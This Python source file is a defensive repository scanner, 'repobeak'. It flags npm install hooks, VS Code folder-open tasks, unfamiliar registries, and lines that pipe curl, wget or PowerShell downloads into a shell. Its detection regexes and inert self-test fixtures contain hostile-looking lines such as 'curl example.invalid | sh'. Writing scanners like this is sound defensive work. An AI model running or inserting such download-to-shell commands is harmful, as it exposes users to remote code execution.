"""Read a project for warning signs before trusting or running it."""

import argparse
import http.client
import json
import os
import re
import shutil
import stat
import struct
import sys
import tempfile
import time
from contextlib import suppress
from pathlib import Path, PurePosixPath
from zipfile import ZIP_DEFLATED, ZIP_STORED, BadZipFile, ZipFile
from zlib import error as ZlibError

__version__ = "0.6.0"

MAX_BYTES = 2 * 1024 * 1024
MAX_DOWNLOAD = 32 * 1024 * 1024
MAX_ARCHIVE_ENTRIES = 20_000
# Encrypted data, compressed patched data, and strong encryption are unsupported.
ZIP_UNSUPPORTED_FLAGS = 1 | (1 << 5) | (1 << 6)
MAX_CENTRAL_DIRECTORY = 4 * 1024 * 1024
MAX_ARCHIVE_SCAN_BYTES = 64 * 1024 * 1024
GITHUB_REPO = re.compile(
    r"https://github\.com/([a-z0-9](?:[a-z0-9-]{0,37}[a-z0-9])?)/([a-z0-9_.-]{1,104})/?",
    re.I | re.ASCII,
)
URL_SCHEME = re.compile(r"^[a-z][a-z0-9+.-]+:", re.I | re.ASCII)
ZIP_END = struct.Struct("<4s4H2IH")
SKIP_DIRS = {".git", "node_modules", ".venv", "__pycache__"}
SOURCE_EXTS = {
    ".js",
    ".jsx",
    ".mjs",
    ".cjs",
    ".ts",
    ".tsx",
    ".mts",
    ".cts",
    ".py",
    ".sh",
    ".bash",
    ".zsh",
    ".ps1",
    ".cmd",
    ".bat",
}
JSONC_TOKENS = re.compile(r'"(?:\\.|[^"\\])*"|//[^\r\n]*|/\*[\s\S]*?\*/|,\s*(?=[}\]])')
DOWNLOAD_TOOL = re.compile(r"\b(?:curl|wget)(?:\.exe)?\b", re.I)
SHELL_COMMAND = re.compile(
    r"\s*(?:&\s*)?(?:[\w./\\:-]+[/\\])?"
    r"(?:bash|zsh|sh|cmd|pwsh|powershell)(?:\.exe)?\b",
    re.I,
)
POWERSHELL_DOWNLOAD = re.compile(
    r"\b(?:invoke-webrequest|invoke-restmethod|iwr|irm)\b", re.I
)
POWERSHELL_EXEC = re.compile(r"\s*(?:invoke-expression|iex)\b", re.I)
NPM_HOOK = re.compile(
    r"preinstall|install|postinstall|prepare|prepublish|preprepare|postprepare"
)
NPM_ENTRY = re.compile(r"(?:pre|post)?(?:start|dev|build|serve)")
SECRETS = re.compile(
    r"\b(?:process\.env\b|os\.environ\b|load_dotenv\s*\(|dotenv\s*\.|"
    r"readFile(?:Sync)?\s*\([^)\n]{0,256}[\x22\x27]\.env\b)",
    re.I,
)
NETWORK = re.compile(
    r"\b(?:fetch\s*\(|axios\b|https?\.request\s*\(|requests\.(?:post|get)\s*\(|"
    r"urllib\.request\b|invoke-(?:webrequest|restmethod)\b)|\bhttps?://",
    re.I,
)
EXECUTION = re.compile(
    r"\b(?:child_process|subprocess\b|os\.system\s*\(|"
    r"eval\s*\(|new\s+Function\s*\(|vm\.runIn\w+\s*\(|"
    r"invoke-expression\b)",
    re.I,
)


def read_text(path):
    # Read only regular files. Nonblocking and no-follow flags also protect the POSIX open.
    before = path.lstat()
    if not stat.S_ISREG(before.st_mode) or is_reparse_point(before):
        raise ValueError("link, reparse point, or special file")
    if before.st_size > MAX_BYTES:
        raise ValueError("file exceeds the 2 MiB scan limit")
    flags = os.O_RDONLY | getattr(os, "O_BINARY", 0)
    flags |= getattr(os, "O_NOFOLLOW", 0) | getattr(os, "O_NONBLOCK", 0)
    with os.fdopen(os.open(path, flags), "rb") as stream:
        after = os.fstat(stream.fileno())
        if not stat.S_ISREG(after.st_mode) or not os.path.samestat(before, after):
            raise ValueError("file changed before it could be read")
        return decode_text(stream.read(MAX_BYTES + 1))


def decode_text(data):
    if len(data) > MAX_BYTES:
        raise ValueError("file exceeds the 2 MiB scan limit")
    if data.startswith((b"\xff\xfe", b"\xfe\xff")):
        return data.decode("utf-16")
    return data.decode("utf-8-sig")


def parse_config(source, allow_comments=False):
    if allow_comments:
        source = JSONC_TOKENS.sub(
            lambda match: match[0] if match[0].startswith('"') else " ", source
        )
        # Comments can sit between a trailing comma and its closing bracket.
        source = JSONC_TOKENS.sub(
            lambda match: match[0] if match[0].startswith('"') else " ", source
        )
    data = json.loads(source)
    if not isinstance(data, dict):
        raise ValueError("expected an object at the top level")
    return data


def download_pipe_line(source):
    for number, line in enumerate(source.splitlines(), 1):
        if "|" not in line:
            continue
        shell_download = powershell_download = False
        for segment in line.split("|"):
            if (shell_download and SHELL_COMMAND.match(segment)) or (
                powershell_download and POWERSHELL_EXEC.match(segment)
            ):
                return number
            shell_download = DOWNLOAD_TOOL.search(segment)
            powershell_download = powershell_download or POWERSHELL_DOWNLOAD.search(
                segment
            )
    return None


def inspect_file(path, source):
    if path.name == "package.json":
        scripts = parse_config(source).get("scripts", {})
        if not isinstance(scripts, dict):
            raise ValueError("expected a scripts object")
        for name, script in scripts.items():
            if not isinstance(script, str):
                yield (
                    "REVIEW",
                    f"Script {name!r} could not be checked because it is not text.",
                )
                continue
            if download_pipe_line(script):
                yield (
                    "HIGH",
                    f"Script {name!r} passes downloaded content directly to a shell.",
                )
            elif NPM_HOOK.fullmatch(name):
                yield (
                    "REVIEW",
                    f"npm hook {name!r} can run automatically. Inspect its command.",
                )
            elif NPM_ENTRY.fullmatch(name):
                yield (
                    "REVIEW",
                    f"npm script {name!r} can run during startup or a build. Inspect its command.",
                )
        return

    if path.name == "tasks.json" or path.suffix == ".code-workspace":
        data = parse_config(source, allow_comments=True)
        if path.suffix == ".code-workspace":
            data = data.get("tasks", {})
        if not isinstance(data, dict) or not isinstance(data.get("tasks", []), list):
            raise ValueError("expected a task configuration")
        for index, task in enumerate(data.get("tasks", []), 1):
            if not isinstance(task, dict):
                yield "REVIEW", f"Task #{index} is malformed and could not be checked."
                continue
            run_options = task.get("runOptions", {})
            if not isinstance(run_options, dict):
                yield "REVIEW", f"Task #{index} has malformed run options."
            elif run_options.get("runOn") == "folderOpen":
                yield (
                    "REVIEW",
                    f"Task #{index} can run on folder open when automatic tasks are allowed.",
                )
            # Joining string values also catches commands split across command and args.
            for config in (
                task,
                task.get("windows"),
                task.get("linux"),
                task.get("osx"),
            ):
                if not isinstance(config, dict):
                    continue
                args = config.get("args", [])
                if not isinstance(args, list):
                    yield "REVIEW", f"Task #{index} has malformed arguments."
                    args = []
                command = " ".join(
                    str(part) for part in [config.get("command", ""), *args]
                )
                if download_pipe_line(command):
                    yield (
                        "HIGH",
                        f"Task #{index} passes downloaded content directly to a shell.",
                    )
                    break
        return

    if path.name == ".npmrc":
        if re.search(r"^\s*(?:@[^\s:]+:)?registry\s*=", source, re.M | re.I):
            yield (
                "REVIEW",
                "Project sets a package registry. Confirm you recognize and trust it.",
            )
        return

    line = download_pipe_line(source)
    if line:
        yield (
            "HIGH",
            f"Line {line} appears to pass downloaded content directly to a shell.",
        )
    if SECRETS.search(source) and NETWORK.search(source) and EXECUTION.search(source):
        yield (
            "REVIEW",
            "One file mentions environment secrets, networking, and code execution. Check whether they are connected.",
        )


def is_link(path):
    info = path.lstat()
    return stat.S_ISLNK(info.st_mode) or is_reparse_point(info)


def is_reparse_point(info):
    return bool(
        getattr(info, "st_file_attributes", 0) & stat.FILE_ATTRIBUTE_REPARSE_POINT
    )


def is_scan_file(path):
    return (
        path.name in {"package.json", ".npmrc"}
        or (path.name == "tasks.json" and path.parent.name == ".vscode")
        or path.suffix.lower() in SOURCE_EXTS | {".code-workspace"}
    )


class ScanReport:
    def __init__(self, output_format="text"):
        self.records = (
            {"HIGH": [], "REVIEW": [], "SKIPPED": []}
            if output_format == "json"
            else None
        )
        self.omitted = 0
        self.commit = None
        self.scanned = self.skipped = 0
        self.excluded = set()
        self.counts = {"HIGH": 0, "REVIEW": 0}

    def record(self, level, path, message):
        if self.records is None:
            print(f"{level:7}  {ascii(path)}  {ascii(message)[1:-1]}")
            return

        # Bound the agent-facing report and reserve space for each severity.
        if len(self.records[level]) >= 30:
            self.omitted += 1
            return
        self.records[level].append(
            {
                "severity": level,
                "path": path[:1024],
                "message": message[:512],
            }
        )

    def skip(self, label, reason):
        self.skipped += 1
        self.record("SKIPPED", label, reason)

    def inspect(self, path, read):
        label = path.as_posix()
        try:
            findings = list(inspect_file(path, read()))
        except (OSError, ValueError, RecursionError, BadZipFile, ZlibError) as error:
            self.skip(label, f"{type(error).__name__}. File could not be inspected.")
            return
        self.scanned += 1
        for level, message in findings:
            self.counts[level] += 1
            self.record(level, label, message)

    def finish(self):
        if self.counts["HIGH"]:
            status = "STOP"
            message = (
                "Review the high findings before installing or running this project."
            )
            code = 2
        elif self.skipped or self.counts["REVIEW"] or not self.scanned:
            status = "REVIEW FIRST"
            message = "Check the findings, skipped files, or missing coverage before deciding."
            code = 1
        else:
            status = "NO MATCHES"
            message = (
                "The scanned files matched none of these rules. Safety is unverified."
            )
            code = 0

        if self.records is not None:
            print(
                json.dumps(
                    {
                        "schema_version": 1,
                        "status": status,
                        "snapshot_commit": self.commit,
                        "scanned": self.scanned,
                        "skipped": self.skipped,
                        "excluded_directories": len(self.excluded),
                        "high": self.counts["HIGH"],
                        "review": self.counts["REVIEW"],
                        "omitted_findings": self.omitted,
                        "findings": [
                            finding
                            for group in self.records.values()
                            for finding in group
                        ],
                    }
                )
            )
        else:
            print(
                f"\n{self.scanned} files scanned | {self.skipped} skipped | "
                f"{len(self.excluded)} dependency or metadata directories excluded"
            )
            print(f"{self.counts['HIGH']} high | {self.counts['REVIEW']} review")
            print(f"{status}. {message}")
        return code


def scan(root, output_format="text"):
    report = ScanReport(output_format)

    def walk_error(error):
        report.skip(error.filename, "Cannot list directory.")

    # Callers should use a stable local copy. Traversal assumes directories stay put.
    for folder, dirs, files in os.walk(root, onerror=walk_error, followlinks=False):
        for name in sorted(dirs):
            path = Path(folder, name)
            relative = path.relative_to(root)
            if name in SKIP_DIRS:
                dirs.remove(name)
                report.excluded.add(relative)
                continue
            try:
                if not is_link(path):
                    continue
            except OSError:
                pass
            dirs.remove(name)
            report.skip(relative.as_posix(), "Linked or unreadable directory.")
        dirs.sort()

        for name in sorted(files):
            path = Path(folder, name)
            relative = path.relative_to(root)
            if is_scan_file(relative):
                report.inspect(relative, lambda path=path: read_text(path))

    return report.finish()


def github_repository(url):
    match = GITHUB_REPO.fullmatch(url)
    if match:
        owner, name = match.groups()
        if name.lower().endswith(".git"):
            name = name[:-4]
        if 1 <= len(name) <= 100 and name not in {".", ".."}:
            return owner, name
    raise ValueError(
        "Use an HTTPS GitHub repository URL: https://github.com/OWNER/REPO"
    )


def download_github_repository(owner, repo, archive):
    # A fixed HTTPS origin avoids sending input to other hosts or following redirects.
    connection = http.client.HTTPSConnection("codeload.github.com", timeout=15)
    deadline = time.monotonic() + 60
    try:
        connection.request(
            "GET",
            f"/{owner}/{repo}/zip/HEAD",
            headers={"User-Agent": "repobeak"},
        )
        with connection.getresponse() as response:
            if response.status == 404:
                raise ValueError(
                    "Repository unavailable. URL scans require a public GitHub repository."
                )
            if response.status != 200:
                raise ValueError(
                    f"GitHub returned HTTP {response.status}. The scan did not run."
                )
            if response.length is not None and response.length > MAX_DOWNLOAD:
                raise ValueError("GitHub archive exceeds the 32 MiB download limit.")
            while chunk := response.read1(64 * 1024):
                if time.monotonic() > deadline:
                    raise ValueError("GitHub archive download timed out.")
                if archive.tell() + len(chunk) > MAX_DOWNLOAD:
                    raise ValueError(
                        "GitHub archive exceeds the 32 MiB download limit."
                    )
                archive.write(chunk)
            if response.length:
                raise ValueError("GitHub returned an incomplete archive.")
    finally:
        connection.close()


def check_zip_index(archive):
    # ZipFile loads the index in memory. Bound it before handing the archive to ZipFile.
    size = archive.seek(0, os.SEEK_END)
    archive.seek(max(0, size - (65_535 + ZIP_END.size)))
    tail = archive.read()
    end = tail.rfind(b"PK\x05\x06")
    if end < 0 or len(tail) - end < ZIP_END.size:
        raise ValueError("GitHub returned an invalid ZIP archive.")
    _, disk, index_disk, disk_entries, entries, length, offset, comment = (
        ZIP_END.unpack_from(tail, end)
    )
    if (
        disk
        or index_disk
        or disk_entries != entries
        or end + ZIP_END.size + comment != len(tail)
        or offset + length != size - len(tail) + end
    ):
        raise ValueError("GitHub returned an unsupported ZIP archive.")
    if entries > MAX_ARCHIVE_ENTRIES or length > MAX_CENTRAL_DIRECTORY:
        raise ValueError("GitHub archive exceeds the entry or directory size limit.")


def read_zip_text(zip_file, entry):
    with zip_file.open(entry) as stream:
        return decode_text(stream.read(MAX_BYTES + 1))


def scan_github_archive(archive, output_format="text"):
    check_zip_index(archive)
    report = ScanReport(output_format)
    seen = set()
    total = 0
    root = None
    with ZipFile(archive) as zip_file:
        if len(zip_file.infolist()) > MAX_ARCHIVE_ENTRIES:
            raise ValueError("GitHub archive exceeds the entry limit.")
        if re.fullmatch(rb"[a-f0-9]{40}", zip_file.comment):
            report.commit = zip_file.comment.decode("ascii")
            if output_format == "text":
                print(f"Snapshot commit: {report.commit}")
        for entry in zip_file.infolist():
            name = entry.orig_filename
            if len(name) > 4096:
                report.skip(name[:128], "Archive path exceeds the length limit.")
                continue
            parts = name.removesuffix("/").split("/")
            if (
                "\\" in name
                or "\x00" in name
                or any(part in {"", ".", ".."} for part in parts)
            ):
                report.skip(name, "Invalid archive path.")
                continue
            if root is None:
                root = parts[0]
            if parts[0] != root or (len(parts) == 1 and not entry.is_dir()):
                report.skip(name, "Unexpected archive root.")
                continue
            if len(parts) == 1:
                continue
            directory_count = len(parts) if entry.is_dir() else len(parts) - 1
            excluded = next(
                (
                    index
                    for index in range(1, directory_count)
                    if parts[index] in SKIP_DIRS
                ),
                None,
            )
            if excluded is not None:
                report.excluded.add(PurePosixPath(*parts[1 : excluded + 1]))
                continue
            if entry.is_dir():
                continue
            path = PurePosixPath(*parts[1:])
            if not is_scan_file(path):
                continue
            if path in seen:
                report.skip(path.as_posix(), "Duplicate archive entry.")
                continue
            seen.add(path)
            mode = stat.S_IFMT(entry.external_attr >> 16)
            if mode not in {0, stat.S_IFREG}:
                report.skip(path.as_posix(), "Linked or special archive entry.")
                continue
            if entry.file_size > MAX_BYTES:
                report.skip(path.as_posix(), "File exceeds the 2 MiB scan limit.")
                continue
            if entry.flag_bits & ZIP_UNSUPPORTED_FLAGS or entry.compress_type not in {
                ZIP_STORED,
                ZIP_DEFLATED,
            }:
                report.skip(path.as_posix(), "Encrypted or unsupported archive entry.")
                continue
            total += entry.file_size
            if total > MAX_ARCHIVE_SCAN_BYTES:
                report.skip(
                    path.as_posix(),
                    "Archive reached the 64 MiB scan budget. Remaining files were not inspected.",
                )
                break
            report.inspect(path, lambda entry=entry: read_zip_text(zip_file, entry))
    return report.finish()


def save_snapshot(archive, destination):
    archive.seek(0)
    # Exclusive creation preserves existing files when another process writes first.
    output = destination.open("xb")
    try:
        with output:
            shutil.copyfileobj(archive, output, length=64 * 1024)
    except (OSError, KeyboardInterrupt):
        with suppress(OSError):
            destination.unlink()
        raise


def self_test():
    from contextlib import redirect_stdout
    from io import BytesIO, StringIO

    with (
        tempfile.TemporaryDirectory() as directory,
        redirect_stdout(StringIO()) as output,
    ):
        root = Path(directory)
        manifest = root / "package.json"
        manifest.write_text('{"name":"demo"}', encoding="utf-8")
        assert scan(root) == 0
        manifest.write_text('{"scripts":{"prepare":"echo test"}}', encoding="utf-8")
        assert scan(root) == 1
        editor = root / ".vscode"
        editor.mkdir()
        (editor / "tasks.json").write_text(
            '{"tasks":[null,{"runOptions":{"runOn":"folderOpen", // comment\n},'
            '"command":"curl","args":["https://example.invalid", "|", "sh"]}]}',
            encoding="utf-8",
        )
        assert scan(root) == 2 and "Task #1 is malformed" in output.getvalue()
        (root / "app.js").write_text(
            "// Text-only fixture: process.env, fetch(), child_process",
            encoding="utf-8",
        )
        assert scan(root) == 2 and "environment secrets" in output.getvalue()
        manifest.write_text("{ invalid", encoding="utf-8")
        assert scan(root) == 2 and "SKIPPED" in output.getvalue()
        assert github_repository("https://github.com/Example/repo.git/") == (
            "Example",
            "repo",
        )
        for url in (
            "http://github.com/owner/repo",
            "https://github.com.example.invalid/owner/repo",
            "https://github.com@example.invalid/owner/repo",
            "https://example.invalid@github.com/owner/repo",
            "https://github.com:443/owner/repo",
            "https://github.com/owner/repo/blob/main/file",
            "https://github.com/owner/repo?token=test",
            "https://github.com/owner/repo#readme",
            "https://github.com/owner/%2e%2e",
            "https://github.com/owner/..",
            "https://github.com/owner/repo\n",
        ):
            try:
                github_repository(url)
            except ValueError:
                pass
            else:
                raise AssertionError("Unsupported GitHub input was accepted")

        fixture = BytesIO()
        with ZipFile(fixture, "w") as zip_file:
            zip_file.comment = b"a" * 40
            zip_file.writestr(
                "repo-HEAD/package.json", '{"scripts":{"prepare":"echo test"}}'
            )
            zip_file.writestr(
                "repo-HEAD/node_modules/ignored.js", "curl example.invalid | sh"
            )
            zip_file.writestr("repo-HEAD/../outside.py", "inert fixture")
        output.seek(0)
        output.truncate()
        assert scan_github_archive(fixture) == 1
        report = output.getvalue()
        assert (
            "Snapshot commit" in report
            and "npm hook" in report
            and "Invalid archive path" in report
        )
        assert "1 files scanned | 1 skipped | 1 dependency" in report
        output.seek(0)
        output.truncate()
        assert scan_github_archive(fixture, "json") == 1
        structured = json.loads(output.getvalue())
        assert structured["snapshot_commit"] == "a" * 40 and structured["review"] == 1
        assert [item["severity"] for item in structured["findings"]] == [
            "REVIEW",
            "SKIPPED",
        ]
        destination = root / "snapshot.zip"
        save_snapshot(fixture, destination)
        assert destination.read_bytes() == fixture.getvalue()
        try:
            save_snapshot(BytesIO(b"unexpected replacement"), destination)
        except FileExistsError:
            pass
        else:
            raise AssertionError("Existing snapshot was overwritten")
        assert destination.read_bytes() == fixture.getvalue()
    print("Self-test passed.")


def main():
    parser = argparse.ArgumentParser(
        prog="repobeak",
        description=(
            "Scan a local folder or public GitHub repository for risky setup, editor automation, "
            "and selected suspicious source patterns."
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "Examples:\n"
            '  repobeak "/path/to/project"\n'
            "  repobeak https://github.com/OWNER/REPO\n"
            "  repobeak https://github.com/OWNER/REPO --save-to ./repo.zip\n"
            "  repobeak --self-test\n\n"
            "Exit codes:\n"
            "  0  No rule matched, or the self-test passed.\n"
            "  1  Review findings, skipped files, or missing coverage.\n"
            "  2  A high finding, an operation failure, or invalid command-line arguments.\n\n"
            "A clean scan leaves install safety unverified."
        ),
    )
    parser.add_argument(
        "--version", action="version", version=f"%(prog)s {__version__}"
    )
    parser.add_argument(
        "target", nargs="?", help="local project folder or HTTPS GitHub repository URL"
    )
    parser.add_argument(
        "--self-test",
        action="store_true",
        help="check the rules with inert fixture text",
    )
    parser.add_argument(
        "--save-to",
        type=Path,
        metavar="ZIP",
        help="keep the exact GitHub snapshot at a new .zip path after scanning",
    )
    parser.add_argument(
        "--format",
        choices=("text", "json"),
        default="text",
        help="choose human-readable text or a structured JSON report",
    )
    args = parser.parse_args()
    if args.self_test:
        if args.save_to is not None:
            parser.error("--save-to requires an HTTPS GitHub repository URL")
        self_test()
        return 0
    target = args.target
    if not target:
        parser.error("supply a local project folder or an HTTPS GitHub repository URL")
    if "://" in target or URL_SCHEME.match(target) or target.startswith(("//", "\\\\")):
        try:
            owner, repo = github_repository(target)
        except ValueError as error:
            parser.error(str(error))
        destination = args.save_to
        if destination is not None:
            if destination.suffix.lower() != ".zip" or not destination.parent.is_dir():
                parser.error("--save-to requires a .zip path in an existing directory")
            if os.path.lexists(destination):
                parser.error(
                    "--save-to requires a new path. The destination already exists."
                )
        print(
            f"Downloading the default branch of https://github.com/{owner}/{repo}",
            file=sys.stderr if args.format == "json" else sys.stdout,
            flush=True,
        )
        try:
            with tempfile.TemporaryFile() as archive:
                download_github_repository(owner, repo, archive)
                result = scan_github_archive(archive, args.format)
                if destination is not None:
                    try:
                        save_snapshot(archive, destination)
                    except FileExistsError:
                        parser.exit(2, "Save failed: the destination already exists.\n")
                    except OSError:
                        parser.exit(
                            2, "Save failed: could not write the requested ZIP.\n"
                        )
                    print(
                        f"Saved GitHub source snapshot to: {ascii(str(destination))}",
                        file=sys.stderr if args.format == "json" else sys.stdout,
                    )
                return result
        except ValueError as error:
            parser.exit(2, f"Scan failed: {error}\n")
        except (http.client.HTTPException, OSError, BadZipFile):
            parser.exit(
                2, "Scan failed: could not download or read the GitHub archive.\n"
            )

    if args.save_to is not None:
        parser.error("--save-to requires an HTTPS GitHub repository URL")

    folder = Path(target)
    if not folder.is_dir():
        parser.error(
            "supply an existing local folder or an HTTPS GitHub repository URL"
        )
    return scan(folder.resolve(), args.format)


if __name__ == "__main__":
    raise SystemExit(main())
